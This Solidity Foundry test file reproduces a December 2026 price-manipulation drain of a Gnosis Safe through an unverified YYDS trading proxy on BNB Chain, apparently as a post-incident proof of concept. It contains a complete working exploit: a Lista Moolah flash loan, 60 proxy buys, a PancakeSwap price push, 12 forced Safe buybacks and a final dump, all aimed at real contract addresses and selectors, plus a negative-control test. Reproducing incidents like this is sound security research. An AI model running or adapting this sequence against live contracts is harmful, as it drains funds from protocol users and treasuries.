// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import {Test} from "forge-std/Test.sol";

// YYDS treasury-backed trading-proxy spot-price-manipulation drain PoC (BNB Chain, 2026-12-15). Offline suite.
//
// Reproduces the realized loss end to end on a localhost anvil fork warmed from the archive.
// Every protocol call is a typed call on the real BSC contracts in the snapshot: the Lista Moolah
// flash loan, the PancakeRouter swaps, the YYDS token, its YYDS/USDT pair, the unverified trading
// proxy, and the Gnosis Safe that funds it. The only cheats are deal()/vm.label in the negative
// control; the exploit path uses no deal.
//
// @KeyInfo - Total Lost : ~69.1K USDT (the attacker swapped it to 161.85 BNB)
// Attacker : https://bscscan.com/address/0xa0ccd7c80058ade6c1fa1a88c00493dc28ec201d
// Attack Contract : https://bscscan.com/address/0x3432895386431e883163764e93ea08eb948a1e27
// Vulnerable Contract : https://bscscan.com/address/0x812b8b239e551fbe987d02e6c7fcbc5e49894880
// Attack Tx : https://bscscan.com/tx/0xeef71d0eb5513e120ba11a70b7fd8a36cb567ce0af35e65994f4ab85f24701f1
//
// @Analysis
// The proxy (ERC1967 proxy 0x812b8b23..., implementation 0x1f4671e5.., not verified) is a public trading
// entry for YYDS. After the caller's swap on the YYDS/USDT pair it makes the OPPOSITE trade with the funds of
// a Gnosis Safe (0x5a1204f5..) that has approved it, sized from the pair's CURRENT reserves:
//   buy  (selector 0x7ddbdfee): the Safe sells YYDS into the pair and the caller takes 91.125% of their USDT back.
//   sell (selector 0x17961b24): the Safe pays USDT into the pair and buys YYDS back.
// No reference-price check stops these trades, so the proxy trades the Safe's funds at whatever spot price the
// caller sets. The attacker sandwiches the Safe: crash the price with 60 buys, push it up with a direct swap,
// then force 12 expensive buybacks. The USDT working capital is a no-fee flash loan from Lista DAO Moolah.
//
// Run with evm_version = cancun (set in foundry.toml): the proxy call reverts under shanghai.

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPair {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract YYDS_exp is Test {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant YYDS = IERC20(0x9DAfb5c77863f9D690460a0A8ee488c3a3645021);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IPair constant PAIR = IPair(0x727dE295bEb49d54520662d5D3c62f16818CA88B); // token0 = USDT, token1 = YYDS
    address constant PROXY = 0x812b8b239e551fbe987d02E6c7fcBC5e49894880;
    address constant SAFE = 0x5A1204f50857f4Ce152A2E11401d68D30aEb7d14;

    bytes4 constant PROXY_BUY = 0x7ddbdfee; // (uint256 usdtIn, uint256 minOut, uint256 deadline)
    bytes4 constant PROXY_SELL = 0x17961b24; // (uint256 yydsIn, uint256 minOut, uint256 deadline)

    uint256 constant SELLS = 12;
    // On a sell the proxy makes the Safe pay 100,985 USDT into the pair for every 100,000 USDT the seller takes out.
    uint256 constant SAFE_PAYS_PER_100K = 100_985;

    bool controlMode;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 139_464_517);
        vm.label(address(USDT), "USDT");
        vm.label(address(YYDS), "YYDS");
        vm.label(address(MOOLAH), "Lista Moolah");
        vm.label(address(ROUTER), "PancakeRouter");
        vm.label(PROXY, "YYDS trading proxy");
        vm.label(SAFE, "Gnosis Safe (victim)");
    }

    function testExploit() public {
        // The default test contract address already holds 26.54 USDT on BSC at this block, so profit is a difference.
        uint256 usdtBefore = USDT.balanceOf(address(this));
        uint256 safeUsdtBefore = USDT.balanceOf(SAFE);
        uint256 safeYydsBefore = YYDS.balanceOf(SAFE);

        USDT.approve(address(MOOLAH), type(uint256).max);
        MOOLAH.flashLoan(address(USDT), 500_000 ether, "");

        uint256 profit = USDT.balanceOf(address(this)) - usdtBefore;
        emit log_named_decimal_uint("Attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("Safe USDT lost", safeUsdtBefore - USDT.balanceOf(SAFE), 18);
        emit log_named_decimal_uint("Safe YYDS lost", safeYydsBefore - YYDS.balanceOf(SAFE), 18);
        // Same figure as the attack transaction, which swapped exactly this much USDT to BNB at the end.
        assertEq(profit, 69_121_664_448_118_285_291_177, "profit differs from the attack transaction");
        assertEq(YYDS.balanceOf(address(this)), 0, "YYDS left over");
    }

    function onMoolahFlashLoan(uint256, bytes calldata) external {
        require(msg.sender == address(MOOLAH), "only Moolah");
        USDT.approve(address(ROUTER), type(uint256).max);
        USDT.approve(PROXY, type(uint256).max);
        YYDS.approve(address(ROUTER), type(uint256).max);
        YYDS.approve(PROXY, type(uint256).max);

        if (controlMode) {
            _runControl();
            return;
        }

        // Step 2: 60 buys through the proxy. Each makes the Safe sell YYDS into the pair, crashing the price.
        for (uint256 i = 0; i < 60; i++) {
            _callProxy(PROXY_BUY, 5000 ether);
        }

        // Step 3: direct buy on PancakeSwap pushes the YYDS price back up (the price manipulation).
        _swap(address(USDT), address(YYDS), 200_000 ether);

        // Step 4: 12 sells through the proxy, sized so that the Safe's USDT is spent in 12 equal parts
        //         buying YYDS back at the inflated price.
        for (uint256 i = 0; i < SELLS; i++) {
            uint256 safePays = USDT.balanceOf(SAFE) / (SELLS - i);
            _callProxy(PROXY_SELL, _yydsToSellFor(safePays * 100_000 / SAFE_PAYS_PER_100K));
        }

        // Step 5: dump the rest. Moolah pulls the 500,000 USDT back after this callback returns.
        _swap(address(YYDS), address(USDT), YYDS.balanceOf(address(this)));
    }

    // Negative control: the SAME proxy buy/sell round trip but WITHOUT the step-3 price push. With no price
    // manipulation between the crash buys and the forced buybacks, the Safe buys YYDS back at the same low
    // price it sold at, so the sandwich extracts nothing and the attacker only loses swap and token fees.
    // This isolates the step-3 price manipulation as the sole source of the attacker's gain. Cheat-OK: the
    // capital is dealt instead of flash-borrowed because the benign path has nothing to repay with.
    function testControl_NoPricePushNoProfit() public {
        deal(address(USDT), address(this), 500_000 ether);
        controlMode = true;
        uint256 before = USDT.balanceOf(address(this));
        // Reuse the same approvals + benign body through the Moolah-less path.
        USDT.approve(address(ROUTER), type(uint256).max);
        USDT.approve(PROXY, type(uint256).max);
        YYDS.approve(address(ROUTER), type(uint256).max);
        YYDS.approve(PROXY, type(uint256).max);
        _runControl();
        int256 net = int256(USDT.balanceOf(address(this))) - int256(before);
        emit log_named_decimal_int("control net USDT (no price push)", net, 18);
        assertLt(net, 0);
    }

    function _runControl() internal {
        // Same 60 crash buys as the exploit.
        for (uint256 i = 0; i < 60; i++) {
            _callProxy(PROXY_BUY, 5000 ether);
        }
        // NO step-3 price push here.
        // Same 12 forced buybacks, but with no inflated price they just move value at the crashed rate.
        // Guard each sell against the YYDS actually held so the benign path cannot revert on a short balance.
        for (uint256 i = 0; i < SELLS; i++) {
            uint256 safePays = USDT.balanceOf(SAFE) / (SELLS - i);
            uint256 want = _yydsToSellFor(safePays * 100_000 / SAFE_PAYS_PER_100K);
            uint256 have = YYDS.balanceOf(address(this));
            uint256 sell = want > have ? have : want;
            if (sell == 0) break;
            _callProxy(PROXY_SELL, sell);
        }
        // Dump whatever YYDS is left.
        uint256 bal = YYDS.balanceOf(address(this));
        if (bal > 0) {
            _swap(address(YYDS), address(USDT), bal);
        }
    }

    // YYDS to sell so that the pair pays about `usdtOut`: the PancakeSwap price with its 0.25% fee, grossed up for
    // the 3% the token keeps from a transfer into the pair.
    function _yydsToSellFor(uint256 usdtOut) internal view returns (uint256) {
        (uint256 reserveUsdt, uint256 reserveYyds,) = PAIR.getReserves(); // token0 = USDT, token1 = YYDS
        uint256 amountIn = reserveYyds * usdtOut * 10_000 / ((reserveUsdt - usdtOut) * 9975);
        return amountIn * 100 / 97;
    }

    function _callProxy(bytes4 selector, uint256 amount) internal {
        (bool ok,) = PROXY.call(abi.encodeWithSelector(selector, amount, uint256(1), block.timestamp));
        require(ok, "proxy call failed");
    }

    function _swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = from;
        path[1] = to;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}
